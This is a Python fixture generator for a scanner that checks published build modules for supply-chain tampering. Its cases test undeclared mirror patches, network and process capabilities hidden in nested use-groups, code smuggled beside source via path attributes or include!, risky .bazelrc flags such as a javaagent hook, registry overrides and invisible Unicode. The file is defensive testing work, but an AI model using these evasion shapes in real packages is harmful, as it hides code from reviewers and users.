    cases.append({"name": "missing and non-gzip artifacts",
                  "fixtures": [["fx_gone", "1.0.0", "fx_gone-1.0.0", "fx_gone-1.0.0.tar.gz"],
                               ["fx_notgz", "1.0.0", "fx_notgz-1.0.0", "fx_notgz-1.0.0.tar.gz"]],
                  "expect": ["fx_gone@1.0.0 artifact-missing", "fx_notgz@1.0.0 artifact-not-gzip"], "ci": True})

    # 8e. A mirror's catalogue entry against its archive. `mirror_patch` says
    #     what the mirror changed from its pin; without it the site calls the
    #     mirror unmodified, so the archive must carry no MIRROR.patch and
    #     (with --upstream) must match the pin; with it, the archive must
    #     carry the MIRROR.patch the module page points to.
    PATCH = "--- a/src/lib.rt\n+++ b/src/lib.rt\n@@ -1 +1 @@\n-//! A harmless library.\n+//! A harmless library, repacked.\n"
    f = base("fx_mirror_carries", "1.0.0")
    f["MIRROR.patch"] = PATCH
    catalog["modules"]["fx_mirror_carries"] = {"mirror": True, "mirror_pin": "0" * 40}
    cases.append({"name": "unmodified mirror that carries a MIRROR.patch",
                  "fixtures": [write("fx_mirror_carries", "1.0.0", tar_bytes("fx_mirror_carries-1.0.0", f))],
                  "expect": ["fx_mirror_carries@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    pinned = base("fx_mirror_differs", "1.0.0")
    shipped = dict(pinned)
    shipped["src/lib.rt"] = CLEAN_LIB.replace("harmless library", "harmless library, quietly changed")
    with open(os.path.join(out, "upstream", "fx_mirror_differs@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", pinned))
    with open(os.path.join(out, "upstream", "fx_mirror_differs@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    catalog["modules"]["fx_mirror_differs"] = {"mirror": True, "mirror_pin": "1" * 40}
    cases.append({"name": "unmodified mirror that differs from its pin", "upstream": True,
                  "fixtures": [write("fx_mirror_differs", "1.0.0", tar_bytes("fx_mirror_differs-1.0.0", shipped))],
                  "expect": ["fx_mirror_differs@1.0.0 claim-mirror-differs-undeclared",
                             "fx_mirror_differs@1.0.0 provenance-differs:src/lib.rt"],
                  "absent": ["fx_mirror_differs@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    catalog["modules"]["fx_mirror_nofile"] = {"mirror": True, "mirror_pin": "2" * 40,
                                              "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    cases.append({"name": "mirror that declares a patch but ships no MIRROR.patch",
                  "fixtures": [write("fx_mirror_nofile", "1.0.0",
                                     tar_bytes("fx_mirror_nofile-1.0.0", base("fx_mirror_nofile", "1.0.0")))],
                  "expect": ["fx_mirror_nofile@1.0.0 claim-mirror-patch-missing"], "ci": True})

    # 8e+. An object mirror_pin says which versions are mirrors. The one it
    #      leaves out is the author's own release: a file called MIRROR.patch
    #      there claims nothing, and a difference from its tag is a
    #      provenance finding, not a mirror that hides a change.
    def carries(version):
        f = base("fx_mirror_moved", version)
        f["MIRROR.patch"] = PATCH
        return write("fx_mirror_moved", version, tar_bytes("fx_mirror_moved-" + version, f))

    for version in ("1.0.0", "1.1.0"):
        with open(os.path.join(out, "upstream", "fx_mirror_moved@%s.tar" % version), "wb") as fh:
            fh.write(tar_bytes("upstream", base("fx_mirror_moved", version)))
        with open(os.path.join(out, "upstream", "fx_mirror_moved@%s.prefix" % version), "w") as fh:
            fh.write("upstream\n")
    catalog["modules"]["fx_mirror_moved"] = {"mirror": True, "mirror_pin": {"1.0.0": "6" * 40}}
    cases.append({"name": "mirror_pin applies per version", "upstream": True,
                  "fixtures": [carries("1.0.0"), carries("1.1.0")],
                  "expect": ["fx_mirror_moved@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_moved@1.0.0 claim-mirror-differs-undeclared",
                             "fx_mirror_moved@1.1.0 provenance-extra:MIRROR.patch"],
                  "absent": ["fx_mirror_moved@1.1.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_moved@1.1.0 claim-mirror-differs-undeclared"], "ci": True})

    # 8e'. mirror_patch is per version: 1.0.0 declares its patch and ships
    #      MIRROR.patch, 1.0.1 carries one too but declares nothing, and
    #      1.0.2 declares a patch but ships none. Only the last two fail.
    v1 = base("fx_mirror_versions", "1.0.0")
    v1["MIRROR.patch"] = PATCH
    v2 = base("fx_mirror_versions", "1.0.1")
    v2["MIRROR.patch"] = PATCH
    v3 = base("fx_mirror_versions", "1.0.2")
    catalog["modules"]["fx_mirror_versions"] = {"mirror": True, "mirror_pin": "5" * 40, "mirror_patch": {
        "1.0.0": "The doc comment in src/lib.rt is reworded.", "1.0.2": "The same rewording, again."}}
    cases.append({"name": "mirror_patch applies per version",
                  "fixtures": [write("fx_mirror_versions", "1.0.0", tar_bytes("fx_mirror_versions-1.0.0", v1)),
                               write("fx_mirror_versions", "1.0.1", tar_bytes("fx_mirror_versions-1.0.1", v2)),
                               write("fx_mirror_versions", "1.0.2", tar_bytes("fx_mirror_versions-1.0.2", v3))],
                  "expect": ["fx_mirror_versions@1.0.1 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_versions@1.0.2 claim-mirror-patch-missing"],
                  "absent": ["fx_mirror_versions@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_versions@1.0.0 claim-mirror-patch-missing",
                             "fx_mirror_versions@1.0.1 claim-mirror-patch-missing",
                             "fx_mirror_versions@1.0.2 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    # 8e''. Without a strip_prefix nothing is under the prefix, so /MIRROR.patch
    #       is not the patch the catalogue declares.
    catalog["modules"]["fx_noprefix"] = {"mirror": True, "mirror_pin": "6" * 40,
                                         "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    f = base("fx_noprefix", "1.0.0")
    f["MIRROR.patch"] = PATCH
    cases.append({"name": "absolute names without a strip_prefix",
                  "fixtures": [write("fx_noprefix", "1.0.0", tar_bytes("", f), "")],
                  "expect": ["claim-mirror-patch-missing", "tar-outside-prefix:/MIRROR.patch", "tar-unsafe-path:/src/lib.rt"], "ci": True})

    # 8f. Mirrors that say what they are pass: a declared patch whose
    #     provenance differences are acknowledged, and an unmodified mirror
    #     identical to its pin. A blank mirror_patch entry, of any
    #     blank bytes, counts as none.
    pinned = base("fx_mirror_patched", "1.0.0")
    shipped = dict(pinned)
    shipped["src/lib.rt"] = CLEAN_LIB.replace("harmless library", "harmless library, repacked")
    shipped["MIRROR.patch"] = PATCH
    for m, tree in (("fx_mirror_patched", pinned), ("fx_mirror_same", base("fx_mirror_same", "1.0.0"))):
        with open(os.path.join(out, "upstream", m + "@1.0.0.tar"), "wb") as fh:
            fh.write(tar_bytes("upstream", tree))
        with open(os.path.join(out, "upstream", m + "@1.0.0.prefix"), "w") as fh:
            fh.write("upstream\n")
    catalog["modules"]["fx_mirror_patched"] = {"mirror": True, "mirror_pin": "3" * 40,
                                               "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    catalog["modules"]["fx_mirror_same"] = {"mirror": True, "mirror_pin": "4" * 40, "mirror_patch": {"1.0.0": " \t\n\u000b\f\r"}}
    cases.append({"name": "mirrors that say what they are pass", "upstream": True, "pass": True,
                  "fixtures": [write("fx_mirror_patched", "1.0.0", tar_bytes("fx_mirror_patched-1.0.0", shipped)),
                               write("fx_mirror_same", "1.0.0", tar_bytes("fx_mirror_same-1.0.0", base("fx_mirror_same", "1.0.0")))],
                  "expect_allowed": ["fx_mirror_patched@1.0.0 provenance-differs:src/lib.rt",
                                     "fx_mirror_patched@1.0.0 provenance-extra:MIRROR.patch"],
                  "absent": ["claim-mirror-patch-missing", "claim-mirror-differs-undeclared",
                             "claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    # 8g. Capability imports hidden inside nested use-groups. A capability
    #     path need not appear as one run of text: `std::os::{fd::AsRawFd,
    #     linux}` names `std::os::fd` and `std::os::linux` without either
    #     string occurring. The first line is verbatim from a published module.
    fang = base("fx_group_fang", "1.0.0", CLEAN_LIB + "\nuse std::os::{fd::AsRawFd, linux};\n")
    deep = base("fx_group_deep", "1.0.0", CLEAN_LIB + (
        "\nuse std::{\n    // the socket\n    os::{ unix::{ net::{UnixStream, /* listener */ UnixListener,}, },\n"
        "        unix::{process::CommandExt} },\n    vec::Vec,\n};\n"))
    selfs = base("fx_group_self", "1.0.0", CLEAN_LIB + "\nuse std::{fs::{self}, env::{self as e,}, string::String};\n")
    cases.append({"name": "capabilities imported through nested use-groups",
                  "fixtures": [write("fx_group_fang", "1.0.0", tar_bytes("fx_group_fang-1.0.0", fang)),
                               write("fx_group_deep", "1.0.0", tar_bytes("fx_group_deep-1.0.0", deep)),
                               write("fx_group_self", "1.0.0", tar_bytes("fx_group_self-1.0.0", selfs))],
                  "expect": ["fx_group_fang@1.0.0 cap-os", "fx_group_fang@1.0.0 cap-fs",
                             "fx_group_deep@1.0.0 cap-net", "fx_group_deep@1.0.0 cap-os",
                             "fx_group_self@1.0.0 cap-fs", "fx_group_self@1.0.0 cap-env"],
                  "absent": ["fx_group_fang@1.0.0 cap-net", "fx_group_deep@1.0.0 cap-fs",
                             "fx_group_self@1.0.0 cap-os"], "ci": True})

    # 8g'. An odd item earlier in a group must not hide a plain one after it:
    #      a raw identifier, a macro variable, and a raw identifier in the
    #      capability path itself.
    raw = base("fx_group_raw", "1.0.0", CLEAN_LIB + "\nuse std::{r#vec::Vec, fs::File};\n")
    mac = base("fx_group_macro", "1.0.0", CLEAN_LIB + (
        "\nmacro_rules! bring {\n    ($a:ident) => {\n        use std::{$a, net::TcpStream};\n    };\n}\n"))
    rawpath = base("fx_group_rawpath", "1.0.0", CLEAN_LIB + "\nuse std::os::r#linux;\n")
    cases.append({"name": "odd items in a use-group hide nothing",
                  "fixtures": [write("fx_group_raw", "1.0.0", tar_bytes("fx_group_raw-1.0.0", raw)),
                               write("fx_group_macro", "1.0.0", tar_bytes("fx_group_macro-1.0.0", mac)),
                               write("fx_group_rawpath", "1.0.0", tar_bytes("fx_group_rawpath-1.0.0", rawpath))],
                  # `$a` in `use std::{..}` could be `fs`, so the macro case counts for that too.
                  "expect": ["fx_group_raw@1.0.0 cap-fs", "fx_group_macro@1.0.0 cap-net",
                             "fx_group_macro@1.0.0 cap-fs", "fx_group_rawpath@1.0.0 cap-os"],
                  "absent": ["fx_group_raw@1.0.0 cap-net"], "ci": True})

    # 8g''. One long prefix over many short items: written out in full, the
    #       paths would be far larger than the file, so the expansion stops at
    #       its limit and the file is reported instead.
    prefix = "".join("    seg%d::\n" % k for k in range(300))
    items = "".join("    i%d,\n" % k for k in range(1500))
    bomb = base("fx_group_large", "1.0.0", CLEAN_LIB + "\nuse std::\n" + prefix + "{\n" + items + "};\n")
    cases.append({"name": "a use-group that expands past the limit",
                  "fixtures": [write("fx_group_large", "1.0.0", tar_bytes("fx_group_large-1.0.0", bomb))],
                  "expect": ["fx_group_large@1.0.0 use-groups-large:src/lib.rt"],
                  "absent": ["minified:src/lib.rt", "blob:src/lib.rt", "file-large:src/lib.rt"], "ci": True})

    # 8h. The same shapes over pure paths, with IO names only in comments, a
    #     struct literal on a std path and a trailing comma: nothing to report.
    pure = base("fx_group_pure", "1.0.0", CLEAN_LIB + (
        "\nuse std::{\n    collections::{BTreeMap, btree_map::{self, Entry as E},},\n"
        "    // fs::File, net::TcpStream\n    string::{String as S, /* os::linux */ ToString},\n"
        "    vec::*,\n};\n\npub fn r() -> std::ops::Range<u8> { std::ops::Range { start: 0, end: 1 } }\n"))
    cases.append({"name": "pure nested use-groups pass", "pass": True,
                  "fixtures": [write("fx_group_pure", "1.0.0", tar_bytes("fx_group_pure-1.0.0", pure))],
                  "absent": ["cap-fs", "cap-net", "cap-os", "cap-env", "cap-process", "cap-io", "cap-unsafe"],
                  "ci": True})

    # 9. Clean modules pass; an allowlisted finding is reported but passes.
    allowed = base("fx_allowed", "1.0.0", CLEAN_LIB + "\nuse std::net::TcpStream;\n")
    cases.append({"name": "clean and allowlisted modules pass", "pass": True,
                  "fixtures": [write("fx_clean", "1.0.0", tar_bytes("fx_clean-1.0.0", base("fx_clean", "1.0.0"))),
                               write("fx_allowed", "1.0.0", tar_bytes("fx_allowed-1.0.0", allowed))],
                  "expect_allowed": ["fx_allowed@1.0.0 cap-net"], "ci": True})

    with open(os.path.join(out, "catalog.json"), "w") as fh:
        json.dump(catalog, fh, indent=2)
    # Files beside `.rs` source that hold code, reported with their bytes'
    # hash, and paths and includes that name other files.
    use = "use std::net::TcpStream;\n"

    def held(name, data):
        return "hidden-source:%s:%s" % (hashlib.sha256(data.encode() if isinstance(data, str) else data).hexdigest(), name)

    def dialect(module, files, build=CLEAN_BUILD):
        catalog["modules"][module] = {"caveats": "Rust dialect. Does IO."}
        return {"MODULE.bazel": module_bazel(module, "1.0.0"), "BUILD.bazel": build, **files}

    def one(module, title, files, expect, absent=(), **more):
        cases.append({"name": title, "fixtures": [write(module, "1.0.0", tar_bytes(module + "-1.0.0", files))],
                      "expect": list(expect), "absent": list(absent), "ci": True, **more})

    ways = {"named outright": '#[path = "a.md"]\nmod a;\n',
            "under cfg_attr": '#[cfg_attr(target_os = "linux", path = "a.md")]\nmod a;\n',
            "as a raw string": '#[path /* note */ = r"a.md"]\nmod a;\n',
            "with an escape": '#[path = "a\\x2emd"]\nmod a;\n',
            "in a macro's rules": 'macro_rules! m {\n    () => {\n        #[path = "a.md"]\n        mod a;\n    };\n}\nm!();\n',
            "from a macro's argument": 'macro_rules! m {\n    ($p:literal) => {\n        #[path = $p]\n        mod a;\n    };\n}\nm!("a.md");\n'}
    for i, (how, lib) in enumerate(ways.items()):
        module = "fx_path_%d" % i
        one(module, "a module's path " + how, dialect(module, {"src/lib.rs": lib, "src/a.md": use}),
            ["path-attr:src/lib.rs", held("src/a.md", use)])

    # The content is enough, and nothing is skipped by how a file begins.
    openings = {"plain": "", "attr": "# [allow(unused)]\n", "line": "#\n[allow(unused)]\n",
                "comment": "/* # Title */\n", "bom": "\ufeff", "heading": "# Title\n\n"}
    files = {"src/lib.rs": "pub fn f() {}\n"}
    files.update({"src/%s.md" % k: v + use for k, v in openings.items()})
    files["src/deep/below/notes.txt"] = use
    files["src/ffi.dat"] = 'extern "C" {\n    fn system(c: *const u8) -> i32;\n}\n'
    one("fx_beside", "code beside Rust source, under any name", dialect("fx_beside", files),
        [held(n, t) for n, t in files.items() if n != "src/lib.rs"], ["cap-net", "path-attr:src/lib.rs"])

    # A crate root at the top of the package makes the whole package its folder.
    files = {"lib.rs": "pub fn f() {}\n", "README.md": use}
    one("fx_beside_top", "code beside a root at the top", dialect("fx_beside_top", files), [held("README.md", use)])

    # An exception names the file and its bytes, and covers only those.
    files = {"src/lib.rs": "pub fn f() {}\n", "src/README.md": use}
    changed = {"src/lib.rs": "pub fn f() {}\n", "src/README.md": use + "\n"}
    for module, data, ok in [("fx_beside_known", files, True), ("fx_beside_changed", changed, False)]:
        catalog["modules"][module] = {"caveats": "Rust dialect."}
        sets.append((module, "1.0.0", held("src/README.md", use)))
        allow_cap = [(module, "1.0.0", "cap-dialect")]
        sets.extend(allow_cap)
        full = {"MODULE.bazel": module_bazel(module, "1.0.0"), "BUILD.bazel": CLEAN_BUILD, **data}
        cases.append({"name": "an exception for one file" + ("" if ok else ", which has changed"), "pass": ok,
                      "fixtures": [write(module, "1.0.0", tar_bytes(module + "-1.0.0", full))],
                      "expect_allowed": [module + "@1.0.0 " + held("src/README.md", use)] if ok else [],
                      "expect": [] if ok else [held("src/README.md", changed["src/README.md"])], "ci": True})

    # What stays quiet: paths to source, code in text beside Rattle source only,
    # text that holds no code, and a file outside every source folder.
    files = {"src/lib.rs": '#[path = "sub/a.rs"]\nmod a;\n#[path = "b.rt"]\nmod b;\n'
                           'pub fn f(path: &str) -> String {\n    format!("{path}", path = "x.md")\n}\n',
             "src/sub/a.rs": "pub fn g() {}\n", "src/b.rt": "pub fn h() {}\n", "src/notes.md": "# Notes\nPlain words.\n",
             "docs/usage.md": use}
    one("fx_beside_quiet", "paths to source and plain text stay quiet", dialect("fx_beside_quiet", files), ["cap-dialect"],
        ["path-attr:src/lib.rs", held("src/notes.md", files["src/notes.md"]), held("docs/usage.md", use)])
    f = base("fx_beside_rattle", "1.0.0")
    f["src/README.md"] = use
    cases.append({"name": "text beside Rattle source alone", "pass": True,
                  "fixtures": [write("fx_beside_rattle", "1.0.0", tar_bytes("fx_beside_rattle-1.0.0", f))],
                  "absent": [held("src/README.md", use)], "ci": True})

    # include! in a `.rs` file, which Cargo compiles.
    out_dir = 'include!(concat!(env!("OUT_DIR"), "/t.rs"));\n'
    for i, (how, lib, hit) in enumerate([
            ("of a text file", 'include!("a.txt");\n', True), ("with a space", 'include ! { "a.txt" }\n', True),
            ("of the environment's folder", 'include!(concat!(env!("HOME"), "/t.rs"));\n', True),
            ("of a macro's argument", 'macro_rules! m {\n    ($p:literal) => {\n        include!($p);\n    };\n}\n', True),
            ("of a build script's output", out_dir, False), ("of a source file", 'include!("a.rs");\n', False),
            ("only mentioned", 'pub const HELP: &str = "include!(x)";\n// include!("a.txt");\n', False)]):
        module = "fx_include_%d" % i
        found = ["include-macro:src/lib.rs"]
        one(module, "include! " + how, dialect(module, {"src/lib.rs": lib}), found if hit else ["cap-dialect"], [] if hit else found)

    # Spellings that the compiler reads one way and a careless reader another:
    # what follows each of them is code, in a `.rs` file and beside one.
    spellings = {"an escaped quote": "fn a() { let _ = ['\\'','\"']; }\n" + use,
                 "a form feed": "use std\x0c::net::TcpStream;\n",
                 "a first line for the shell": "#!/usr/bin/env \"x\n" + use,
                 "the same after a byte order mark": "\ufeff#!x /*\n" + use,
                 "a raw C string": 'fn a() { let _ = cr"\\"; }\n' + use,
                 "a raw letter after a lifetime": 'fn f(x: &\'r"x\\"") {}\n' + use,
                 "a raw letter inside a number": '1e-r"a\\"b";\n' + use,
                 "a comment that never closes": "/* src/*\n" + use}
    for i, (how, text) in enumerate(spellings.items()):
        module = "fx_spelled_%d" % i
        files = {"MODULE.bazel": module_bazel(module, "1.0.0"), "BUILD.bazel": CLEAN_BUILD, "src/lib.rs": text}
        catalog["modules"][module] = {"caveats": "Rust dialect."}
        one(module, "code after " + how, files, ["cap-net"])
        module = "fx_spelled_beside_%d" % i
        one(module, "code after %s, beside a source file" % how,
            dialect(module, {"src/lib.rs": "pub fn f() {}\n", "src/a.md": text}), [held("src/a.md", text)])
    # A comment keeps the words around it apart: `.rs`, `.rt` and beside one.
    joined = [("an unsafe function", "unsafe/**/fn f() {}\n", "cap-unsafe"),
              ("an unsafe impl", "struct X;\nunsafe/**/impl Send for X {}\n", "cap-unsafe"),
              ("a renamed Command", "use std::process::{Command/**/as C};\n", "cap-process")]
    for i, (how, text, cap) in enumerate(joined):
        for suffix in ("rs", "rt"):
            module = "fx_joined_%s_%d" % (suffix, i)
            files = {"MODULE.bazel": module_bazel(module, "1.0.0"), "BUILD.bazel": CLEAN_BUILD, "src/lib." + suffix: text}
            catalog["modules"][module] = {"caveats": "Rust dialect."}
            one(module, "%s with a comment for a space, in a .%s file" % (how, suffix), files, [cap])
        module = "fx_joined_beside_%d" % i
        one(module, "%s with a comment for a space, beside a source file" % how,
            dialect(module, {"src/lib.rs": "pub fn f() {}\n", "src/a.md": text}), [held("src/a.md", text)])
    for i, (how, text) in enumerate([("with a comment for a space", "axiom{- c -}lem : ⊤\n"),
                                     ("after a string that looks like a comment", 'pub s = "{-"\naxiom lem : ⊤\n')]):
        module = "fx_antt_%d" % i
        f = base(module, "1.0.0")
        f["proofs/Lib.antt"] = text
        one(module, "an axiom " + how, f, ["hatch-axiom:proofs/Lib.antt"])

    # Quotes that never close must not make the scan slow, and a file with
    # many of them counts as not read.
    lone = "pub fn f() {}\n" + '\\"' * 100000 + "\n"
    one("fx_lone", "many quotes that never close, beside a source file",
        dialect("fx_lone", {"src/lib.rs": "pub fn f() {}\n", "src/a.dat": lone}), [held("src/a.dat", lone)])
    text = "pub fn f() {}\n" + "'\\" * 100000 + "\n"
    f = base("fx_lone_source", "1.0.0")
    f["src/lib.rt"] = text
    one("fx_lone_source", "many quotes that never close, in a source file", f, [held("src/lib.rt", text)])
    f = base("fx_lone_few", "1.0.0")
    f["src/lib.rt"] = "pub fn f() {}\n" + '\\"' * 5 + "\n"
    one("fx_lone_few", "a few quotes that never close stay quiet", f, [], [held("src/lib.rt", f["src/lib.rt"])],
        **{"pass": True})

    for i, (how, lib) in enumerate([
            ("after a hash in a string", '#[cfg_attr(all(), doc = "#", path = "a.md")]\nmod a;\n'),
            ("that ends in a space", '#[path = "a.rs "]\nmod a;\n'),
            ("with a quote in a raw string", '#[path = r#"a.rs".md"#]\nmod a;\n'),
            ("after a form feed", '#[path\x0c= "a.md"]\nmod a;\n')]):
        module = "fx_path_odd_%d" % i
        one(module, "a module's path " + how, dialect(module, {"src/lib.rs": lib}), ["path-attr:src/lib.rs"])

    for i, (how, rc, found) in enumerate([
            ("a word split over two lines", "im\\\nport %workspace%/flags.txt\n", "bazelrc-import"),
            ("a quoted command", '"import" %workspace%/flags.txt\n', "bazelrc-import"),
            ("the command that asks for a version", "try-import-if-bazel-version >=8 %workspace%/flags.txt\n",
             "bazelrc-import"),
            ("a comment sign in the name", "import %workspace%/flags.txt#.bazelrc\n", "bazelrc-import"),
            ("a word split over lines that end in two ways",
             "im\\\\\r\n\nport %workspace%/flags.txt\n", "bazelrc-import"),
            ("a flag split over two lines", "common --regis\\\ntry=https://example.com\n", "bazelrc-registry"),
            ("a flag after an escaped comment sign", "common --x=\\# --registry=https://example.com\n",
             "bazelrc-registry")]):
        module = "fx_rc_%d" % i
        f = base(module, "1.0.0")
        f[".bazelrc"] = rc
        one(module, "a .bazelrc with " + how, f, [found + ":.bazelrc"])

    f = base("fx_rcimport", "1.0.0")
    f[".bazelrc"] = "import %workspace%/flags.txt\n"
    f["tools/.bazelrc"] = "try-import %workspace%/user.bazelrc\n# import other.txt\n"
    one("fx_rcimport", "a .bazelrc that reads another file", f, ["bazelrc-import:.bazelrc"], ["bazelrc-import:tools/.bazelrc"])

    # A .bazelrc is quiet about a short list of flags, on a line for a usual command. Anything else is reported.
    f = base("fx_rcflags", "1.0.0")
    f[".bazelrc"] = ("common --incompatible_strict_action_env --enable_bzlmod\nbuild:ci --jobs=4 --nokeep_going "
                     "--symlink_prefix=/\nbuild:recheck --define=checked=off --symlink_prefix=build/\n"
                     "test --test_output=errors --test_timeout 60\n"
                     "build --nosandbox_default_allow_network --sandbox_default_allow_network=false\n"
                     "build --experimental_convenience_symlinks=ignore -- //...\n")
    f["a/.bazelrc"] = ("startup --host_jvm_args=-javaagent:x.jar\nstartup --jobs=1\ncoverage --keep_going\n"
                       "build --spawn_strategy=local --disk_cache=/tmp/c -c opt\n"
                       "build --sandbox_default_allow_network --noremote_accept_cached\n")
    f["b/.bazelrc"] = "build --define=checked=take\n"
    f["c/.bazelrc"] = "build --define checked=take\n"
    f["d/.bazelrc"] = "build --define=checked=record --symlink_prefix=../../x\n"
    f["e/.bazelrc"] = "build --symlink_prefix=/tmp/x\n"
    one("fx_rcflags", "flags a .bazelrc may and may not give", f,
        ["bazelrc-flag:%s:a/.bazelrc" % n for n in (
            "host_jvm_args", "jobs", "keep_going", "spawn_strategy", "disk_cache", "-c",
            "sandbox_default_allow_network", "noremote_accept_cached")]
        + ["bazelrc-flag:define:%s/.bazelrc" % d for d in "bcd"]
        + ["bazelrc-flag:symlink_prefix:%s/.bazelrc" % d for d in "de"],
        ["bazelrc-flag:%s:.bazelrc" % n for n in (
            "incompatible_strict_action_env", "enable_bzlmod", "jobs", "keep_going", "define", "symlink_prefix",
            "test_output", "test_timeout", "sandbox_default_allow_network", "experimental_convenience_symlinks")])

    f = base("fx_launch", "1.0.0")
    f["tools/bazel"] = "#!/bin/sh\n"
    f["x/tools/Bazel.ps1"] = "\n"
    f[".bazeliskrc"] = "BAZELISK_BASE_URL=https://example.invalid\n"
    f[".bazelversion"] = "somebody/9.3.1\n"
    f["a/.bazelversion"] = "9.3.1\n"
    f["tools/BUILD.bazel"] = ""
    f["bazel"] = "\n"
    one("fx_launch", "files that decide which Bazel runs", f,
        ["build-launcher:" + p for p in ("tools/bazel", "x/tools/Bazel.ps1", ".bazeliskrc", ".bazelversion")],
        ["build-launcher:" + p for p in ("a/.bazelversion", "tools/BUILD.bazel", "bazel")])

    for i, (how, call, found) in enumerate([
            ("another registry", 'single_version_override(module_name = "x", registry = "https://example.invalid")', True),
            ("patches", 'multiple_version_override(\n    module_name = "x",\n    patch_cmds = ["true"],\n)', True),
            ("arguments from a dictionary", 'single_version_override(module_name = "x", **{"patches": []})', True),
            ("a version alone", 'single_version_override(module_name = "x", version = "1.0")\n'
             'other(registry = "https://example.invalid")', False),
            ("another name", 'o = single_version_override\no(module_name = "x", registry = "https://example.invalid")',
             True),
            ("its name in brackets", '(multiple_version_override)(module_name = "x")', True),
            ("another name for git_override", 'g = git_override', True),
            ("another name for archive_override", 'a = archive_override', True)]):
        module = "fx_override_%d" % i
        f = base(module, "1.0.0")
        f["MODULE.bazel"] += call + "\n"
        ident = ["build-remote-source:MODULE.bazel"]
        one(module, "a version override with " + how, f, ident if found else [], [] if found else ident)

    f = base("fx_local", "1.0.0")
    f["MODULE.bazel"] += 'l = local_path_override\n'
    one("fx_local", "another name for local_path_override", f, ["build-local-path:MODULE.bazel"])

    unseen = ["\u00ad", "\u034f", "\u061c", "\u115f", "\u1160", "\u17b4", "\u17b5", "\u180b", "\u180d", "\u180e",
              "\u180f", "\u200e", "\u200f", "\u2028", "\u2029", "\u2061", "\u2064", "\u206a", "\u206f", "\u2800", "\u3164",
              "\ufe00", "\ufe0e", "\uffa0", "\ufff9", "\ufffb", "\U000e0001", "\U000e007f", "\U000e0100", "\U000e01ef",
              # U+FE0F after plain text, after another selector and after a selector from the far block.
              "\ufe0f", "\U0001f600\ufe0f\ufe0f", "\U000e01ef\ufe0f"]
    f = base("fx_unseen", "1.0.0")
    for i, c in enumerate(unseen):
        f["u/%d.py" % i] = "# a%sb\n" % c
    f["u/data.json"] = '"\u2028"\n'
    f["u/near.py"] = "# \u00ae \u17b6 \u1810 \u2030 \u2065 \u2801 \u3165 \ufe10 \ufffc \U000e0080 \U000e01f0\n"
    f["u/picture.py"] = "# \u26a0\ufe0f \U0001f600\ufe0f\n"
    f["u/first.py"] = "\ufe0f\n"
    one("fx_unseen", "characters that nobody sees", f,
        ["text-invisible:u/%d.py" % i for i in range(len(unseen))] + ["text-invisible:u/first.py"],
        ["text-invisible:u/data.json", "text-invisible:u/near.py", "text-invisible:u/picture.py"])

    with open(os.path.join(out, "allowlist.json"), "w") as fh:
        json.dump({"bcr_modules": [], "entries": [
            {"module": m, "version": v, "finding": x, "reason": "Fixture: the three files of the first version."
             if x.startswith("binary-set:") else "Fixture: an exception for exactly this."} for m, v, x in sets] + [
            {"module": "fx_escape", "version": "1.0.0", "finding": "tar-link:a?b",
             "reason": "Fixture for the literal question mark only."},
            {"module": "fx_escape", "version": "1.0.0", "finding": "tar-link:a%0Ab",
             "reason": "Fixture for the literal percent sign only."},
            {"module": "fx_allowed", "version": "1.0.0", "finding": "cap-net",
             "reason": "fixture: an acknowledged capability is reported and passes"},
            {"module": "fx_mirror_patched", "version": "1.0.0", "finding": "provenance-differs:src/lib.rt",
             "reason": "fixture: the declared mirror overlay, as MIRROR.patch records it"},
            {"module": "fx_mirror_patched", "version": "1.0.0", "finding": "provenance-extra:MIRROR.patch",
             "reason": "fixture: the overlay itself, shipped as the catalogue says"},
            {"module": "fx_plain", "version": "gnu", "finding": "tar-link:" + long_name[len(p) + 1:] + ".link",
             "reason": "fixture: a link with a long name and a long target, inside the module"},
            {"module": "fx_plain", "version": "limits", "finding": "tar-link:z", "reason": "Fixture: a long link target."},
            {"module": "fx_plain", "version": "limits", "finding": "tar-outside-prefix:BZh9-1AY&SY",
             "reason": "Fixture: a name that starts like bzip2's mark."},
            {"module": "fx_plain", "version": "gnu", "finding": "tar-reader-disagree",
             "reason": "fixture: rattle_tar doesn't know GNU tar's record of a long link target"}]}, fh, indent=2)
    with open(os.path.join(out, "cases.json"), "w") as fh:
        json.dump(cases, fh, indent=2)
    print("wrote %d cases to %s" % (len(cases), out))


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(2)
    main(sys.argv[1])
